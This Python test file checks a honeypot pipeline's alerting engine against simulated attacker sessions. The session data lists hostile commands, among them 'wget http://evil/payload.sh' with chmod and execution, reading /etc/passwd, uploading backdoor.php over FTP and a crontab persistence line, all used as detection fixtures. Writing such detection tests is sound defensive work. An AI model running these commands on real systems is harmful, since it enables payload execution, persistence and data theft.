"""Tests for the Investigation Threshold Engine — validates the new
evidence-based alerting architecture with the four design scenarios."""

from pipeline.investigation_threshold_engine import InvestigationThresholdEngine


def _make_session(**overrides) -> dict:
    return {
        "session_id": "test-session",
        "honeypot": "ssh",
        "src_ip": "1.2.3.4",
        "action_count": 0,
        "command_count": 0,
        "credential_count": 0,
        "file_transfers": 0,
        "file_downloads": 0,
        "file_uploads": 0,
        "commands_list": [],
        "observed_behaviors": [],
        "mitre_phases": [],
        "tools_detected": [],
        "directories_visited": [],
        "login_success": False,
        "has_payloads": False,
        "has_c2_beacon": False,
        "has_exploit": False,
        "has_data_exfil": False,
        "has_persistence": False,
        "has_privesc": False,
        "anomaly_score": 0.0,
        "confidence": 0.0,
        "duration": 0,
        "is_demo": False,
        **overrides,
    }


class TestInvestigationThresholdEngine:
    """Validates the four design scenarios from the architecture document."""

    def setup_method(self):
        self.engine = InvestigationThresholdEngine()

    # ─── Scenario A — Masscan → Disconnect ──────────────────────────────
    # Expected: Level 0-1 (Noise/Reconnaissance), No Investigation, No Campaign, No Alert

    def test_scenario_a_masscan_no_alert(self):
        """Masscan probe with single connection only — should be RECONNAISSANCE or NOISE."""
        session = _make_session(
            action_count=1,
            observed_behaviors=["port_scanning"],
            duration=0.5,
        )
        result = self.engine.evaluate(session)
        assert result["level"] in (
            "noise",
            "reconnaissance",
        ), f"Expected noise/recon, got {result['level']}"
        assert result["score"] < 10, (
            f"Score should be below interaction threshold, got {result['score']}"
        )

    # ─── Scenario B — SSH Login → Shell → Commands → Downloads → Logout ─
    # Expected: Investigation, Campaign, Attacker Profile, Medium/High Alert

    def test_scenario_b_ssh_interactive_session(self):
        """Full interactive SSH session with login, commands, downloads."""
        session = _make_session(
            action_count=25,
            command_count=12,
            credential_count=1,
            file_transfers=2,
            file_downloads=2,
            file_uploads=0,
            commands_list=[
                "whoami", "id", "uname -a", "ls -la", "cd /tmp",
                "wget http://evil/payload.sh", "chmod +x payload.sh",
                "./payload.sh", "cat /etc/passwd", "ls /root",
                "tar czf data.tar.gz /var/www", "exit",
            ],
            observed_behaviors=[
                "interactive_login", "shell_execution", "command_execution",
                "environment_discovery", "file_access", "file_download",
            ],
            mitre_phases=[
                "initial_access", "execution", "discovery", "collection",
            ],
            login_success=True,
            directories_visited=["/", "/tmp", "/root", "/var/www"],
            duration=180.0,
        )
        result = self.engine.evaluate(session)
        assert result["level"] in (
            "investigation",
            "incident",
        ), f"Expected investigation/incident, got {result['level']} (score={result['score']})"
        assert result["score"] >= 40, (
            f"Score should meet investigation threshold (40), got {result['score']}"
        )
        assert result["risk"] in ("medium", "high", "critical")
        assert result["primary_behavior"] == "shell_execution" or result[
            "primary_behavior"
        ] in session["observed_behaviors"]

    # ─── Scenario C — FTP Login → Enumerate → Download → Upload → Rename → Logout
    # Expected: Investigation, Campaign, Replay, Behavior Summary

    def test_scenario_c_ftp_file_operations(self):
        """FTP session with auth, directory listing, file transfers."""
        session = _make_session(
            honeypot="ftp",
            action_count=18,
            command_count=6,
            credential_count=2,
            file_transfers=4,
            file_downloads=2,
            file_uploads=1,
            commands_list=[
                "USER admin", "PASS password",
                "CWD /configs", "LIST",
                "RETR credentials.txt", "RETR config.php",
                "STOR backdoor.php", "DELE old_backup.sql",
            ],
            observed_behaviors=[
                "interactive_login", "directory_enumeration",
                "file_access", "file_download", "file_upload",
            ],
            mitre_phases=[
                "initial_access", "discovery", "collection", "execution",
            ],
            login_success=True,
            directories_visited=["/", "/configs", "/database"],
            duration=90.0,
        )
        result = self.engine.evaluate(session)
        assert result["level"] in (
            "investigation",
            "incident",
        ), f"Expected investigation/incident, got {result['level']} (score={result['score']})"
        assert result["score"] >= 35
        assert result["primary_behavior"] not in ("interactive_login",), (
            f"Primary should be a file operation, got {result['primary_behavior']}"
        )
        assert result["file_transfers"] == 4

    # ─── Scenario D — HTTP Recon → Auth → SQLi → LFI → Credential Capture
    # Expected: Investigation, MITRE, Campaign, Alert

    def test_scenario_d_http_multi_stage_attack(self):
        """HTTP multi-stage attack with SQL injection, LFI, credential capture."""
        session = _make_session(
            honeypot="http",
            action_count=30,
            command_count=0,
            credential_count=3,
            file_transfers=0,
            observed_behaviors=[
                "sql_execution", "directory_enumeration",
                "credential_capture", "exploit",
            ],
            mitre_phases=[
                "reconnaissance", "initial_access", "execution",
                "credential_access", "collection",
            ],
            login_success=True,
            tools_detected=["sqlmap"],
            has_exploit=True,
            directories_visited=[
                "/", "/admin", "/wp-admin", "/phpmyadmin",
                "/cgi-bin", "/.git",
            ],
            duration=240.0,
            anomaly_score=0.85,
        )
        result = self.engine.evaluate(session)
        assert result["level"] in (
            "investigation",
            "incident",
        ), f"Expected investigation/incident, got {result['level']} (score={result['score']})"
        assert result["score"] >= 40
        assert result["mitre_coverage"] >= 3

    # ─── Edge Cases ─────────────────────────────────────────────────────

    def test_idle_session_noise(self):
        """A single TCP SYN with no follow-up should be NOISE."""
        session = _make_session(
            action_count=1,
            duration=0.1,
        )
        result = self.engine.evaluate(session)
        assert result["level"] == "noise", (
            f"Idle session should be noise, got {result['level']}"
        )

    def test_banner_grab_only(self):
        """A banner grab with no login or commands should be NOISE/RECON."""
        session = _make_session(
            action_count=2,
            observed_behaviors=["port_scanning"],
            duration=1.0,
        )
        result = self.engine.evaluate(session)
        assert result["level"] in ("noise", "reconnaissance")

    def test_failed_logins_only(self):
        """Multiple failed logins but no success — should be recon/interaction."""
        session = _make_session(
            action_count=6,
            credential_count=6,
            observed_behaviors=["password_guessing"],
            duration=30.0,
        )
        result = self.engine.evaluate(session)
        assert result["level"] in (
            "reconnaissance",
            "interaction",
        ), f"Expected recon/interaction, got {result['level']}"

    def test_incident_level_persistence(self):
        """Persistence commands should push to INCIDENT level."""
        session = _make_session(
            action_count=40,
            command_count=15,
            credential_count=3,
            file_transfers=5,
            commands_list=[
                "crontab -e", "echo '* * * * * /shell.sh' | crontab",
                "chmod +x /root/backdoor", "systemctl enable backdoor",
            ],
            observed_behaviors=[
                "interactive_login", "shell_execution",
                "persistence", "defense_evasion",
                "privilege_escalation",
            ],
            mitre_phases=[
                "initial_access", "execution", "persistence",
                "defense_evasion", "privilege_escalation",
            ],
            login_success=True,
            has_persistence=True,
            has_privesc=True,
            duration=600.0,
            anomaly_score=0.9,
        )
        result = self.engine.evaluate(session)
        assert result["level"] == "incident", (
            f"Expected incident, got {result['level']} (score={result['score']})"
        )
        assert result["score"] >= 80
        assert result["risk"] == "critical"

    def test_explainability_output(self):
        """Every evaluation must produce an explainable result."""
        session = _make_session(
            action_count=20,
            command_count=8,
            credential_count=5,
            file_transfers=2,
            file_downloads=2,
            commands_list=["whoami", "ls", "cat /etc/passwd", "wget http://x/payload"],
            observed_behaviors=[
                "interactive_login", "environment_discovery", "file_download",
            ],
            mitre_phases=["initial_access", "discovery", "collection"],
            login_success=True,
            directories_visited=["/", "/tmp", "/etc"],
            duration=120.0,
        )
        result = self.engine.evaluate(session)
        explain = result.get("explainability", {})
        assert "why_level" in explain, "Missing why_level explanation"
        assert "key_factors" in explain, "Missing key_factors"
        assert "score_breakdown" in explain, "Missing score_breakdown"
        assert len(explain.get("key_factors", [])) > 0, (
            "Should have at least one key factor"
        )

    def test_demo_sessions_tagged(self):
        """Demo sessions should still generate investigations but be marked."""
        session = _make_session(
            action_count=30,
            command_count=10,
            credential_count=2,
            file_transfers=3,
            observed_behaviors=[
                "interactive_login", "shell_execution", "file_download",
            ],
            mitre_phases=["initial_access", "execution", "collection"],
            login_success=True,
            is_demo=True,
            duration=200.0,
        )
        result = self.engine.evaluate(session)
        assert result["level"] in ("investigation", "incident"), (
            f"Expected investigation/incident, got {result['level']}"
        )
        assert result["score"] >= 35

    def test_scenario_a_level_never_reaches_investigation(self):
        """Assert that simple probes never reach investigation level."""
        for i in range(20):
            session = _make_session(
                session_id=f"probe-{i}",
                action_count=1,
                observed_behaviors=["port_scanning"],
                duration=0.3,
                tools_detected=["masscan"] if i % 2 == 0 else [],
            )
            result = self.engine.evaluate(session)
            assert result["level"] in ("noise", "reconnaissance"), (
                f"Probe {i} should not reach interaction (level={result['level']}, score={result['score']})"
            )

    def test_threat_summary_present(self):
        """Every evaluation must include a threat summary."""
        session = _make_session(action_count=1)
        result = self.engine.evaluate(session)
        assert result.get("threat_summary"), "Missing threat_summary"

    def test_evidence_summary_present(self):
        """Every evaluation must include an evidence summary."""
        session = _make_session(action_count=1)
        result = self.engine.evaluate(session)
        assert result.get("evidence_summary"), "Missing evidence_summary"
